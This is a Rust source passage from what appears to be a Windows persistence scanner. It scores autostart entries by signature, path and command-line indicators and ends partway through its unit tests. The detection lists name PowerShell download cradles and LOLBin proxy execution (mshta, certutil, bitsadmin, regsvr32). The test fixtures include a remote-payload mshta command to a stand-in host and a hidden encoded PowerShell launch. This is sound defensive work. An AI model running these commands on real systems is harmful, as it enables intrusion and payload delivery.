//! Heuristic risk scoring engine producing explainable findings and MITRE ATT&CK
//! references for every discovered persistence entry.

use crate::model::{Category, PersistenceEntry, RiskHint, RiskLevel, SignatureStatus};
use crate::path_util::{
    file_name_lower, is_unauthenticode_script_or_exec, suspicious_path_reason, tokenize_args,
};

/// Evaluates all persistence entries in-place, populating `risk_hints`, `risk_score`,
/// and `risk_level`.
pub fn evaluate_all(entries: &mut [PersistenceEntry]) {
    for entry in entries {
        evaluate_entry(entry);
    }
}

/// Evaluates a single persistence entry in-place.
pub fn evaluate_entry(entry: &mut PersistenceEntry) {
    let mut hints = Vec::new();
    let mut score: u32 = 0;

    evaluate_signature_and_file(entry, &mut hints, &mut score);
    evaluate_path_risk(entry, &mut hints, &mut score);
    evaluate_command_lolbins(entry, &mut hints, &mut score);
    evaluate_category_rules(entry, &mut hints, &mut score);

    // Deterministic hint ordering: highest severity first, then code alphabetically.
    hints.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| a.code.cmp(&b.code))
    });
    hints.dedup_by(|a, b| a.code == b.code);

    let clamped_score = u8::try_from(score.min(100)).unwrap_or(100);
    let max_hint_sev = hints
        .iter()
        .map(|h| h.severity)
        .max()
        .unwrap_or(RiskLevel::Clean);

    let score_level = score_to_level(clamped_score);
    entry.risk_hints = hints;
    entry.risk_score = clamped_score;
    entry.risk_level = max_hint_sev.max(score_level);
}

fn score_to_level(score: u8) -> RiskLevel {
    match score {
        0 => RiskLevel::Clean,
        1..=24 => RiskLevel::Low,
        25..=49 => RiskLevel::Medium,
        50..=74 => RiskLevel::High,
        _ => RiskLevel::Critical,
    }
}

fn evaluate_signature_and_file(
    entry: &PersistenceEntry,
    hints: &mut Vec<RiskHint>,
    score: &mut u32,
) {
    let Some(ev) = &entry.evidence else {
        return;
    };

    let default_mitre = Some(entry.category.default_mitre());

    match ev.signature.status {
        SignatureStatus::Invalid => {
            *score += 85;
            hints.push(RiskHint::new(
                "SIG_INVALID",
                RiskLevel::Critical,
                "Invalid or tampered Authenticode signature",
                "WinVerifyTrust reported an invalid digest, broken signature, or explicitly distrusted certificate.",
                default_mitre,
            ));
        }
        SignatureStatus::Revoked => {
            *score += 85;
            hints.push(RiskHint::new(
                "SIG_REVOKED",
                RiskLevel::Critical,
                "Revoked signing certificate",
                "The target file is signed with a certificate that has been revoked by its issuer.",
                default_mitre,
            ));
        }
        SignatureStatus::UntrustedRoot => {
            *score += 60;
            hints.push(RiskHint::new(
                "SIG_UNTRUSTED_ROOT",
                RiskLevel::High,
                "Untrusted or self-signed certificate",
                "The target binary chains to an untrusted certificate authority or self-signed root.",
                default_mitre,
            ));
        }
        SignatureStatus::Unsigned => {
            *score += 35;
            hints.push(RiskHint::new(
                "SIG_UNSIGNED",
                RiskLevel::Medium,
                "Unsigned persistence target",
                "Target executable or script lacks a valid Authenticode or Windows catalog signature.",
                default_mitre,
            ));
        }
        SignatureStatus::Expired => {
            *score += 25;
            hints.push(RiskHint::new(
                "SIG_EXPIRED",
                RiskLevel::Medium,
                "Expired signing certificate",
                "The Authenticode signature uses an expired certificate without a valid countersignature.",
                default_mitre,
            ));
        }
        SignatureStatus::MissingFile => {
            let sev = if matches!(entry.category, Category::Ifeo | Category::Winlogon) {
                *score += 35;
                RiskLevel::Medium
            } else {
                *score += 18;
                RiskLevel::Low
            };
            hints.push(RiskHint::new(
                "TARGET_FILE_MISSING",
                sev,
                "Target file does not exist on disk",
                "Dangling persistence entry references a missing file (possible cleanup remnant or binary-planting opportunity).",
                default_mitre,
            ));
        }
        SignatureStatus::Error => {
            *score += 25;
            let detail = ev
                .signature
                .error_detail
                .as_deref()
                .unwrap_or("OS, file access, or cryptographic error during verification.");
            hints.push(RiskHint::new(
                "SIG_VERIFICATION_ERROR",
                RiskLevel::Medium,
                "Authenticode verification failed with error",
                format!("Unable to verify target signature: {detail}"),
                default_mitre,
            ));
        }
        SignatureStatus::NotApplicable => {
            if entry
                .target_path
                .as_deref()
                .is_some_and(is_unauthenticode_script_or_exec)
            {
                *score += 25;
                hints.push(RiskHint::new(
                    "UNAUTHENTICATED_SCRIPT_TARGET",
                    RiskLevel::Medium,
                    "Unverifiable script or legacy executable target",
                    "Target uses an executable or script format (.bat/.cmd/.hta/.com/.pif) that cannot carry an Authenticode signature.",
                    default_mitre,
                ));
            }
        }
        SignatureStatus::Valid
        | SignatureStatus::CatalogSigned
        | SignatureStatus::UnsupportedPlatform => {}
    }

    // File age heuristic: brand-new files (<= 7 days) warrant closer review, especially if unsigned.
    if let Some(age) = ev.age_days {
        if age <= 7 {
            if matches!(
                ev.signature.status,
                SignatureStatus::Unsigned
                    | SignatureStatus::UntrustedRoot
                    | SignatureStatus::Invalid
                    | SignatureStatus::Revoked
            ) {
                *score += 25;
                hints.push(RiskHint::new(
                    "RECENT_UNTRUSTED_FILE",
                    RiskLevel::High,
                    format!("Recently modified untrusted binary ({age}d old)"),
                    "Unsigned or untrusted persistence target was created or modified within the last 7 days.",
                    default_mitre,
                ));
            } else if !(ev.signature.status.is_trusted() && ev.signature.is_microsoft)
                && entry.category != Category::BrowserExtensions
            {
                *score += 10;
                hints.push(RiskHint::new(
                    "RECENT_FILE",
                    RiskLevel::Low,
                    format!("Recently modified file ({age}d old)"),
                    "Target artifact was created or modified within the last 7 days.",
                    default_mitre,
                ));
            }
        }
    }
}

fn evaluate_path_risk(entry: &PersistenceEntry, hints: &mut Vec<RiskHint>, score: &mut u32) {
    // Browser extensions naturally live under %LOCALAPPDATA% / %APPDATA%.
    if entry.category == Category::BrowserExtensions {
        return;
    }

    let Some(target) = entry.target_path.as_deref() else {
        return;
    };

    if let Some(reason) = suspicious_path_reason(target) {
        let lower = target.replace('/', "\\").to_ascii_lowercase();
        let high_risk_dir = lower.starts_with(r"\\")
            || lower.contains(r"\temp\")
            || lower.contains(r"\tmp\")
            || lower.contains(r"\users\public\")
            || lower.contains(r"\$recycle.bin\")
            || reason.contains("Alternate Data Stream");

        let trusted_signed = entry
            .evidence
            .as_ref()
            .is_some_and(|e| e.signature.status.is_trusted());

        let (sev, pts) = if high_risk_dir {
            (RiskLevel::High, 40)
        } else if trusted_signed {
            (RiskLevel::Low, 12)
        } else {
            (RiskLevel::Medium, 25)
        };

        *score += pts;
        hints.push(RiskHint::new(
            "SUSPICIOUS_PATH",
            sev,
            "Unusual or user-writable execution path",
            format!("{reason}: {target}"),
            Some(entry.category.default_mitre()),
        ));
    }
}

/// Detects obfuscated, hidden-window, execution-policy-bypass, or download-cradle
/// PowerShell command-line flags using token-aware prefix matching.
fn has_obfuscated_powershell_flags(lower_cmd: &str) -> bool {
    if lower_cmd.contains("frombase64string")
        || lower_cmd.contains("downloadstring")
        || lower_cmd.contains("downloadfile")
        || lower_cmd.contains("downloaddata")
        || lower_cmd.contains("net.webclient")
        || lower_cmd.contains("invoke-expression")
        || lower_cmd.contains("invoke-webrequest")
        || lower_cmd.contains("invoke-restmethod")
        || lower_cmd.contains("start-bitstransfer")
        || lower_cmd.contains("iex(")
        || lower_cmd.contains("|iex")
    {
        return true;
    }

    let tokens: Vec<&str> = lower_cmd
        .split(|c: char| c.is_whitespace() || matches!(c, ';' | '|' | '(' | ')' | '"' | '\''))
        .filter(|s| !s.is_empty())
        .collect();
    for (idx, &tok) in tokens.iter().enumerate() {
        if matches!(tok, "iex" | "iwr" | "irm") {
            return true;
        }

        if let Some(raw_flag) = tok.strip_prefix('-').or_else(|| tok.strip_prefix('/')) {
            let (flag, inline_val) = match raw_flag.split_once(':') {
                Some((f, v)) => (f, Some(v)),
                None => (raw_flag, None),
            };
            // PowerShell `-EncodedCommand` abbreviations: `-e`, `-ec`, `-en`, `-enc`, ...
            if flag == "e"
                || flag == "ec"
                || (flag.len() >= 2 && "encodedcommand".starts_with(flag))
            {
                return true;
            }
            // PowerShell `-WindowStyle Hidden` / `-w 1` / `-win h` / `-w:hidden`
            if flag == "w" || (flag.len() >= 2 && "windowstyle".starts_with(flag)) {
                let next_val = inline_val.or_else(|| tokens.get(idx + 1).copied());
                if let Some(val) = next_val {
                    if val == "1" || val.starts_with('h') {
                        return true;
                    }
                }
            }
            // PowerShell `-ExecutionPolicy Bypass` / `-ep bypass` / `-ex bypass`
            if flag == "ep"
                || flag == "ex"
                || (flag.len() >= 2 && "executionpolicy".starts_with(flag))
            {
                let next_val = inline_val.or_else(|| tokens.get(idx + 1).copied());
                if let Some(val) = next_val {
                    if val.starts_with("bypass") || val.starts_with("unrestricted") {
                        return true;
                    }
                }
            }
        }
    }
    false
}

/// Checks whether a command interpreter's command string embeds a suspicious staging
/// directory or remote URL when `evaluate_path_risk` did not already flag `target_path`.
fn inspect_embedded_command_indicators(
    entry: &PersistenceEntry,
    lower_cmd: &str,
    hints: &mut Vec<RiskHint>,
    score: &mut u32,
) {
    let norm = lower_cmd.replace('/', "\\");
    let has_suspicious_path_hint = hints.iter().any(|h| h.code == "SUSPICIOUS_PATH");

    if !has_suspicious_path_hint {
        let high_risk_embed = norm.contains(r"\users\public\")
            || norm.contains(r"\windows\temp\")
            || norm.contains(r"\appdata\local\temp\")
            || norm.contains(r"\temp\")
            || norm.contains(r"\tmp\")
            || norm.contains(r"\$recycle.bin\");
        let med_risk_embed = norm.contains(r"\appdata\roaming\")
            || norm.contains(r"\appdata\local\")
            || norm.contains(r"\programdata\")
                && !norm.contains(r"\programdata\microsoft\windows defender\");

        if high_risk_embed {
            *score += 40;
            hints.push(RiskHint::new(
                "SUSPICIOUS_PATH",
                RiskLevel::High,
                "Command references payload in high-risk writable directory",
                format!(
                    "Interpreter command line references a temporary or world-writable directory: {}",
                    entry.command.as_deref().unwrap_or("")
                ),
                Some(entry.category.default_mitre()),
            ));
        } else if med_risk_embed {
            *score += 25;
            hints.push(RiskHint::new(
                "SUSPICIOUS_PATH",
                RiskLevel::Medium,
                "Command references payload in user-writable directory",
                format!(
                    "Interpreter command line references an AppData/ProgramData path: {}",
                    entry.command.as_deref().unwrap_or("")
                ),
                Some(entry.category.default_mitre()),
            ));
        }
    }

    if lower_cmd.contains("http://") || lower_cmd.contains("https://") {
        *score += 40;
        hints.push(RiskHint::new(
            "LOLBIN_REMOTE_PAYLOAD",
            RiskLevel::High,
            "Command interpreter references a remote URL",
            "Command line invokes a Windows interpreter or host binary with an HTTP/HTTPS URL payload.",
            Some("T1105"),
        ));
    }
}

fn is_allowlisted_default_winlogon_vm_applet(entry: &PersistenceEntry) -> bool {
    entry.category == Category::Winlogon
        && entry.metadata.get("winlogon_value").map(String::as_str) == Some("VmApplet")
        && !entry.metadata.contains_key("winlogon_non_default")
        && !entry.metadata.contains_key("winlogon_hkcu_override")
}

fn evaluate_command_lolbins(entry: &PersistenceEntry, hints: &mut Vec<RiskHint>, score: &mut u32) {
    let Some(cmd) = entry.command.as_deref() else {
        return;
    };
    let lower_cmd = cmd.to_ascii_lowercase();
    let host_exe = entry
        .metadata
        .get("host_executable")
        .or(entry.target_path.as_ref())
        .map(|p| file_name_lower(p))
        .unwrap_or_default();

    // 1. PowerShell with obfuscation / hidden window / download cradle flags
    let tokens = tokenize_args(&lower_cmd);
    let invokes_ps = host_exe == "powershell.exe"
        || host_exe == "pwsh.exe"
        || lower_cmd.contains("powershell")
        || tokens.iter().any(|t| {
            let b = file_name_lower(t);
            b == "pwsh" || b == "pwsh.exe"
        });
    if invokes_ps {
        if has_obfuscated_powershell_flags(&lower_cmd) {
            *score += 70;
            hints.push(RiskHint::new(
                "LOLBIN_POWERSHELL_OBFUSCATED",
                RiskLevel::Critical,
                "Suspicious PowerShell execution flags",
                "Command invokes PowerShell with encoded, hidden-window, policy-bypass, or download-cradle arguments.",
                Some("T1059.001"),
            ));
        } else {
            *score += 25;
            hints.push(RiskHint::new(
                "LOLBIN_POWERSHELL",
                RiskLevel::Medium,
                "PowerShell persistence command",
                "Persistence entry directly invokes PowerShell; verify the script and arguments.",
                Some("T1059.001"),
            ));
        }
    }

    // 2. High-risk script / proxy execution LOLBins
    let is_mshta = host_exe == "mshta.exe"
        || lower_cmd.contains("mshta ")
        || tokens
            .iter()
            .any(|t| matches!(file_name_lower(t).as_str(), "mshta" | "mshta.exe"));
    let is_regsvr_url = (host_exe == "regsvr32.exe" || lower_cmd.contains("regsvr32"))
        && (lower_cmd.contains("http://")
            || lower_cmd.contains("https://")
            || lower_cmd.contains("scrobj.dll"));
    let is_rundll_js = (host_exe == "rundll32.exe" || lower_cmd.contains("rundll32"))
        && (lower_cmd.contains("javascript:") || lower_cmd.contains("vbscript:"));
    let is_certutil_dl = lower_cmd.contains("certutil") && lower_cmd.contains("urlcache");
    let is_bitsadmin = lower_cmd.contains("bitsadmin") && lower_cmd.contains("transfer");
    let is_cmd_download = (host_exe == "cmd.exe"
        || tokens
            .iter()
            .any(|t| matches!(file_name_lower(t).as_str(), "cmd" | "cmd.exe")))
        && (lower_cmd.contains("http://") || lower_cmd.contains("https://"))
        && (lower_cmd.contains("curl") || lower_cmd.contains("wget") || lower_cmd.contains("tar "));

    let is_script_host = matches!(
        host_exe.as_str(),
        "cmd.exe" | "wscript.exe" | "cscript.exe" | "rundll32.exe" | "mshta.exe"
    ) || tokens.iter().any(|t| {
        matches!(
            file_name_lower(t).as_str(),
            "cmd" | "cmd.exe" | "wscript" | "wscript.exe" | "cscript" | "cscript.exe"
        )
    });

    if is_mshta
        || is_regsvr_url
        || is_rundll_js
        || is_certutil_dl
        || is_bitsadmin
        || is_cmd_download
    {
        *score += 65;
        hints.push(RiskHint::new(
            "LOLBIN_PROXY_EXECUTION",
            RiskLevel::High,
            "High-risk LOLBin proxy or script execution",
            "Command uses a Living-off-the-Land binary (mshta/regsvr32/rundll32 script/certutil/bitsadmin/curl download) commonly abused to evade allowlisting.",
            Some("T1218"),
        ));
    } else if is_script_host && !is_allowlisted_default_winlogon_vm_applet(entry) {
        // NEVER exempt cmd.exe, wscript.exe, cscript.exe, mshta.exe, or rundll32.exe
        // based on the Microsoft signature of the host interpreter itself.
        let label = if host_exe.is_empty() {
            "command interpreter".to_string()
        } else {
            host_exe.clone()
        };
        *score += 25;
        hints.push(RiskHint::new(
            "LOLBIN_SCRIPT_HOST",
            RiskLevel::Medium,
            format!("Script or DLL host execution ({label})"),
            "Persistence launches through a Windows command, script, or DLL host binary.",
            Some("T1059"),
        ));
    }

    if (is_script_host || invokes_ps) && !is_allowlisted_default_winlogon_vm_applet(entry) {
        inspect_embedded_command_indicators(entry, &lower_cmd, hints, score);
    }
}

fn evaluate_category_rules(entry: &PersistenceEntry, hints: &mut Vec<RiskHint>, score: &mut u32) {
    match entry.category {
        Category::Ifeo => {
            if entry
                .metadata
                .get("ifeo_accessibility_target")
                .map(String::as_str)
                == Some("true")
            {
                *score += 90;
                hints.push(RiskHint::new(
                    "IFEO_ACCESSIBILITY_HIJACK",
                    RiskLevel::Critical,
                    "IFEO hijack on Windows accessibility binary",
                    "Image File Execution Options Debugger targets a lock-screen accessibility executable (classic SYSTEM backdoor technique).",
                    Some("T1546.012"),
                ));
            } else {
                let mech = entry
                    .metadata
                    .get("ifeo_mechanism")
                    .map_or("Debugger", String::as_str);
                *score += 60;
                hints.push(RiskHint::new(
                    "IFEO_PERSISTENCE",
                    RiskLevel::High,
                    format!("Image File Execution Options {mech} configured"),
                    format!(
                        "IFEO {mech} redirects or triggers execution whenever the target image launches or exits."
                    ),
                    Some("T1546.012"),
                ));
            }
        }
        Category::Winlogon => {
            if entry
                .metadata
                .get("winlogon_hkcu_override")
                .map(String::as_str)
                == Some("true")
            {
                *score += 80;
                hints.push(RiskHint::new(
                    "WINLOGON_HKCU_OVERRIDE",
                    RiskLevel::Critical,
                    "User-level HKCU Winlogon override",
                    "Per-user HKCU Winlogon Shell/Userinit values are not set on clean Windows systems and strongly indicate persistence.",
                    Some("T1547.004"),
                ));
            } else if entry
                .metadata
                .get("winlogon_non_default")
                .map(String::as_str)
                == Some("true")
            {
                *score += 65;
                hints.push(RiskHint::new(
                    "WINLOGON_NON_DEFAULT",
                    RiskLevel::High,
                    "Non-default Winlogon configuration",
                    "Winlogon Shell, Userinit, Notify, or logon helper deviates from standard Windows defaults.",
                    Some("T1547.004"),
                ));
            }
        }
        Category::ScheduledTasks => {
            if entry.metadata.get("task_hidden").map(String::as_str) == Some("true") {
                *score += 30;
                hints.push(RiskHint::new(
                    "TASK_HIDDEN",
                    RiskLevel::Medium,
                    "Hidden scheduled task",
                    "Scheduled task sets <Hidden>true</Hidden> to conceal itself from default Task Scheduler views.",
                    Some("T1053.005"),
                ));
            }
            let is_elevated = entry
                .metadata
                .get("run_level")
                .is_some_and(|v| v.eq_ignore_ascii_case("HighestAvailable"))
                || entry.metadata.get("principal_user").is_some_and(|u| {
                    u.eq_ignore_ascii_case("S-1-5-18") || u.to_ascii_uppercase().contains("SYSTEM")
                });
            let untrusted = entry
                .evidence
                .as_ref()
                .is_some_and(|e| !e.signature.status.is_trusted());
            if is_elevated && untrusted {
                *score += 35;
                hints.push(RiskHint::new(
                    "TASK_ELEVATED_UNTRUSTED",
                    RiskLevel::High,
                    "Elevated scheduled task executing untrusted binary",
                    "Task runs with SYSTEM or HighestAvailable privileges using an unsigned or untrusted target.",
                    Some("T1053.005"),
                ));
            }
            if entry.metadata.get("action_type").map(String::as_str) == Some("ComHandler") {
                if entry.metadata.get("com_hkcu_override").map(String::as_str) == Some("true") {
                    *score += 75;
                    hints.push(RiskHint::new(
                        "TASK_COM_HKCU_HIJACK",
                        RiskLevel::Critical,
                        "Scheduled task COM handler hijacked via HKCU",
                        "Scheduled task COM CLSID resolves through HKCU\\SOFTWARE\\Classes\\CLSID, overriding system COM registration.",
                        Some("T1546.015"),
                    ));
                } else {
                    // Never trust spoofable XML `<Author>` tags; require verified Microsoft signature
                    // on the resolved COM InprocServer32/LocalServer32 binary.
                    let ms_signed = entry.evidence.as_ref().is_some_and(|e| {
                        e.signature.status.is_trusted() && e.signature.is_microsoft
                    });
                    if !ms_signed {
                        *score += 30;
                        hints.push(RiskHint::new(
                            "TASK_COM_HANDLER",
                            RiskLevel::Medium,
                            "Unverified or non-Microsoft COM Handler scheduled task",
                            "Scheduled task triggers a COM CLSID handler whose server binary is unresolved or not validly Microsoft-signed.",
                            Some("T1053.005"),
                        ));
                    }
                }
            }
        }
        Category::Services => {
            if entry.metadata.contains_key("failure_command") {
                *score += 50;
                hints.push(RiskHint::new(
                    "SERVICE_FAILURE_COMMAND",
                    RiskLevel::High,
                    "Service defines recovery FailureCommand",
                    "Windows service recovery FailureCommand executes an arbitrary binary on service failure.",
                    Some("T1543.003"),
                ));
            }
            if entry.metadata.contains_key("service_dll") {
                let ms_signed = entry
                    .evidence
                    .as_ref()
                    .is_some_and(|e| e.signature.status.is_trusted() && e.signature.is_microsoft);
                if !ms_signed {
                    *score += 25;
                    hints.push(RiskHint::new(
                        "SERVICE_NON_MS_DLL",
                        RiskLevel::Medium,
                        "Non-Microsoft svchost ServiceDll",
                        "Auto-start svchost service loads a third-party or unsigned ServiceDll.",
                        Some("T1543.003"),
                    ));
                }
            }
        }
        Category::BrowserExtensions => {
            if entry
                .metadata
                .get("non_store_update_url")
                .map(String::as_str)
                == Some("true")
            {
                *score += 55;
                hints.push(RiskHint::new(
                    "EXT_NON_STORE_UPDATE_URL",
                    RiskLevel::High,
                    "Browser extension uses non-official update URL",
                    "Extension updates from a non-store server outside Chrome Web Store or Edge Add-ons.",
                    Some("T1176"),
                ));
            }
            if entry.metadata.get("firefox_unsigned").map(String::as_str) == Some("true") {
                *score += 60;
                hints.push(RiskHint::new(
                    "EXT_FIREFOX_UNSIGNED",
                    RiskLevel::High,
                    "Unsigned Firefox browser extension",
                    "Firefox reports signedState <= 0 for this active extension.",
                    Some("T1176"),
                ));
            }
            if entry
                .metadata
                .get("registry_external_extension")
                .map(String::as_str)
                == Some("true")
                || entry
                    .metadata
                    .get("sideloaded_or_unpacked")
                    .map(String::as_str)
                    == Some("true")
            {
                *score += 35;
                hints.push(RiskHint::new(
                    "EXT_SIDELOADED",
                    RiskLevel::Medium,
                    "Sideloaded or externally registered extension",
                    "Extension lacks an official store update_url or is injected via Windows Registry.",
                    Some("T1176"),
                ));
            }
            if entry
                .metadata
                .get("policy_force_installed")
                .map(String::as_str)
                == Some("true")
            {
                *score += 25;
                hints.push(RiskHint::new(
                    "EXT_POLICY_FORCED",
                    RiskLevel::Medium,
                    "Policy force-installed browser extension",
                    "Extension is enforced via ExtensionInstallForcelist policy and cannot be removed by the user.",
                    Some("T1176"),
                ));
            }
            if let Some(perms_str) = entry.metadata.get("permissions") {
                let lower = perms_str.to_ascii_lowercase();
                let high_priv = ["nativemessaging", "debugger", "proxy", "webrequestblocking"];
                let broad_access = ["<all_urls>", "*://*/*", "cookies", "clipboardread"];
                let has_high = high_priv.iter().any(|p| lower.contains(p));
                let has_broad = broad_access.iter().any(|p| lower.contains(p));
                if has_high && has_broad {
                    *score += 45;
                    hints.push(RiskHint::new(
                        "EXT_EXCESSIVE_PERMISSIONS",
                        RiskLevel::High,
                        "High-privilege browser extension permissions",
                        format!(
                            "Extension requests sensitive host/native permissions: {perms_str}"
                        ),
                        Some("T1176"),
                    ));
                } else if has_high || has_broad {
                    *score += 20;
                    hints.push(RiskHint::new(
                        "EXT_SENSITIVE_PERMISSIONS",
                        RiskLevel::Low,
                        "Broad browser extension permissions",
                        format!("Extension requests elevated permissions: {perms_str}"),
                        Some("T1176"),
                    ));
                }
            }
        }
        Category::RunKeys | Category::StartupFolders => {}
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::{FileEvidence, SignatureInfo};

    fn make_evidence(status: SignatureStatus, is_ms: bool, age_days: Option<i64>) -> FileEvidence {
        FileEvidence {
            path: r"C:\Test\bin.exe".to_string(),
            exists: status != SignatureStatus::MissingFile,
            size_bytes: Some(12345),
            sha256: Some("a".repeat(64)),
            created_at: None,
            modified_at: None,
            age_days,
            signature: SignatureInfo {
                status,
                publisher: is_ms.then(|| "Microsoft Corporation".to_string()),
                issuer: None,
                is_microsoft: is_ms,
                catalog_path: None,
                error_detail: None,
            },
        }
    }

    #[test]
    fn clean_microsoft_run_entry_scores_clean() {
        let mut entry = PersistenceEntry::new(
            Category::RunKeys,
            r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
            "SecurityHealth",
        );
        entry.target_path = Some(r"C:\Windows\System32\SecurityHealthSystray.exe".to_string());
        entry.command = Some(r"C:\Windows\System32\SecurityHealthSystray.exe".to_string());
        entry.evidence = Some(make_evidence(
            SignatureStatus::CatalogSigned,
            true,
            Some(400),
        ));

        evaluate_entry(&mut entry);
        assert_eq!(entry.risk_level, RiskLevel::Clean);
        assert_eq!(entry.risk_score, 0);
        assert_eq!(entry.risk_hints, []);
    }

    #[test]
    fn unsigned_recent_temp_powershell_scores_critical() {
        let mut entry = PersistenceEntry::new(Category::ScheduledTasks, r"\Custom", "Sync");
        entry.command = Some(
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoP -W Hidden -Enc AAAA"
                .to_string(),
        );
        entry.target_path = Some(r"C:\Users\Public\dropper.exe".to_string());
        entry.evidence = Some(make_evidence(SignatureStatus::Unsigned, false, Some(1)));
        entry
            .metadata
            .insert("task_hidden".to_string(), "true".to_string());

        evaluate_entry(&mut entry);
        assert_eq!(entry.risk_level, RiskLevel::Critical);
        assert_eq!(entry.risk_score, 100);
        assert!(entry
            .risk_hints
            .iter()
            .any(|h| h.code == "LOLBIN_POWERSHELL_OBFUSCATED"));
        assert!(entry
            .risk_hints
            .iter()
            .any(|h| h.code == "RECENT_UNTRUSTED_FILE"));
    }

    #[test]
    fn ifeo_accessibility_hijack_scores_critical() {
        let mut entry = PersistenceEntry::new(
            Category::Ifeo,
            r"HKLM\...\Image File Execution Options\sethc.exe",
            "sethc.exe [Debugger]",
        );
        entry.target_path = Some(r"C:\Windows\System32\cmd.exe".to_string());
        entry
            .metadata
            .insert("ifeo_accessibility_target".to_string(), "true".to_string());
        entry.evidence = Some(make_evidence(
            SignatureStatus::CatalogSigned,
            true,
            Some(500),
        ));

        evaluate_entry(&mut entry);
        assert_eq!(entry.risk_level, RiskLevel::Critical);
        assert!(entry
            .risk_hints
            .iter()
            .any(|h| h.code == "IFEO_ACCESSIBILITY_HIJACK"));
    }

    #[test]
    fn flags_invalid_revoked_untrusted_and_lolbin_proxy_rules() {
        let mut invalid = PersistenceEntry::new(Category::RunKeys, r"HKLM\Run", "Tampered");
        invalid.target_path = Some(r"C:\Program Files\App\bin.exe".to_string());
        invalid.evidence = Some(make_evidence(SignatureStatus::Invalid, false, Some(20)));
        evaluate_entry(&mut invalid);
        assert_eq!(invalid.risk_level, RiskLevel::Critical);
        assert!(invalid.risk_hints.iter().any(|h| h.code == "SIG_INVALID"));

        let mut revoked = PersistenceEntry::new(Category::RunKeys, r"HKLM\Run", "RevokedApp");
        revoked.target_path = Some(r"C:\Program Files\App\rev.exe".to_string());
        revoked.evidence = Some(make_evidence(SignatureStatus::Revoked, false, Some(100)));
        evaluate_entry(&mut revoked);
        assert_eq!(revoked.risk_level, RiskLevel::Critical);
        assert!(revoked.risk_hints.iter().any(|h| h.code == "SIG_REVOKED"));

        let mut mshta = PersistenceEntry::new(Category::RunKeys, r"HKCU\Run", "ProxyRun");
        mshta.command = Some("mshta https://evil.example/payload.hta".to_string());
        mshta.target_path = Some(r"C:\Windows\System32\mshta.exe".to_string());
        evaluate_entry(&mut mshta);
        assert!(mshta.risk_level >= RiskLevel::High);
        assert!(mshta
            .risk_hints
            .iter()
            .any(|h| h.code == "LOLBIN_PROXY_EXECUTION"));
    }

    #[test]
    fn flags_winlogon_hkcu_service_failure_and_firefox_unsigned_extension() {
        let mut wl = PersistenceEntry::new(Category::Winlogon, r"HKCU\...\Winlogon", "Shell");
        wl.metadata
            .insert("winlogon_hkcu_override".to_string(), "true".to_string());
        evaluate_entry(&mut wl);
        assert_eq!(wl.risk_level, RiskLevel::Critical);
        assert!(wl
            .risk_hints
            .iter()
            .any(|h| h.code == "WINLOGON_HKCU_OVERRIDE"));

        let mut svc = PersistenceEntry::new(Category::Services, r"HKLM\Services\Foo", "Foo");
        svc.metadata.insert(
            "failure_command".to_string(),
            r"C:\Temp\recover.exe".to_string(),
        );
        svc.metadata.insert(
            "service_dll".to_string(),
            r"C:\ProgramData\foo.dll".to_string(),
        );
        evaluate_entry(&mut svc);
        assert!(svc.risk_level >= RiskLevel::High);
        assert!(svc
            .risk_hints
            .iter()
            .any(|h| h.code == "SERVICE_FAILURE_COMMAND"));
        assert!(svc
            .risk_hints
            .iter()
            .any(|h| h.code == "SERVICE_NON_MS_DLL"));

        let mut ext = PersistenceEntry::new(
            Category::BrowserExtensions,
            "Mozilla Firefox (default)",
            "Rogue",
        );
        ext.metadata
            .insert("firefox_unsigned".to_string(), "true".to_string());
        ext.metadata.insert(
            "permissions".to_string(),
            "cookies, nativeMessaging, <all_urls>".to_string(),
        );
        evaluate_entry(&mut ext);
        assert!(ext.risk_level >= RiskLevel::High);
        assert!(ext
            .risk_hints
            .iter()
            .any(|h| h.code == "EXT_FIREFOX_UNSIGNED"));
        assert!(ext
            .risk_hints
            .iter()
            .any(|h| h.code == "EXT_EXCESSIVE_PERMISSIONS"));
    }

    #[test]
    fn cmd_exe_and_script_hosts_never_score_clean_even_when_ms_signed() {
        // Case A: Parsed through command-line parser -> target_path = backdoor.bat, host = cmd.exe
        let mut parsed_cmd = PersistenceEntry::new(Category::RunKeys, r"HKCU\Run", "Backdoor");
        parsed_cmd.command = Some(r"cmd.exe /c C:\Users\Public\backdoor.bat".to_string());
        parsed_cmd.target_path = Some(r"C:\Users\Public\backdoor.bat".to_string());
        parsed_cmd.metadata.insert(
            "host_executable".to_string(),
            r"C:\Windows\System32\cmd.exe".to_string(),
        );
        parsed_cmd.evidence = Some(make_evidence(
            SignatureStatus::NotApplicable,
            false,
            Some(30),
        ));
        evaluate_entry(&mut parsed_cmd);
        assert!(parsed_cmd.risk_level >= RiskLevel::High);
        assert!(parsed_cmd.risk_score >= 65);
        assert!(parsed_cmd
            .risk_hints
            .iter()
            .any(|h| h.code == "UNAUTHENTICATED_SCRIPT_TARGET"));
        assert!(parsed_cmd
            .risk_hints
            .iter()
            .any(|h| h.code == "LOLBIN_SCRIPT_HOST"));
        assert!(parsed_cmd
            .risk_hints
            .iter()
            .any(|h| h.code == "SUSPICIOUS_PATH"));

        // Case B: Unparsed/unresolved target_path = Microsoft-signed cmd.exe directly
        let mut raw_cmd = PersistenceEntry::new(Category::RunKeys, r"HKCU\Run", "RawCmd");
        raw_cmd.command = Some(r"cmd.exe /c C:\Users\Public\backdoor.bat".to_string());
        raw_cmd.target_path = Some(r"C:\Windows\System32\cmd.exe".to_string());
        raw_cmd.evidence = Some(make_evidence(
            SignatureStatus::CatalogSigned,
            true,
            Some(400),
        ));
        evaluate_entry(&mut raw_cmd);
        assert!(raw_cmd.risk_level >= RiskLevel::High);
        assert!(raw_cmd.risk_score >= 65);
        assert!(raw_cmd
            .risk_hints
            .iter()
            .any(|h| h.code == "LOLBIN_SCRIPT_HOST"));

        // Case C: Simple cmd.exe /c whoami with Microsoft-signed cmd.exe must NOT be CLEAN 0
        let mut simple_cmd = PersistenceEntry::new(Category::RunKeys, r"HKCU\Run", "SimpleCmd");
        simple_cmd.command = Some("cmd.exe /c whoami".to_string());
        simple_cmd.target_path = Some(r"C:\Windows\System32\cmd.exe".to_string());
        simple_cmd.evidence = Some(make_evidence(
            SignatureStatus::CatalogSigned,
            true,
            Some(400),
        ));
        evaluate_entry(&mut simple_cmd);
        assert!(simple_cmd.risk_level >= RiskLevel::Medium);
        assert!(simple_cmd.risk_score >= 25);

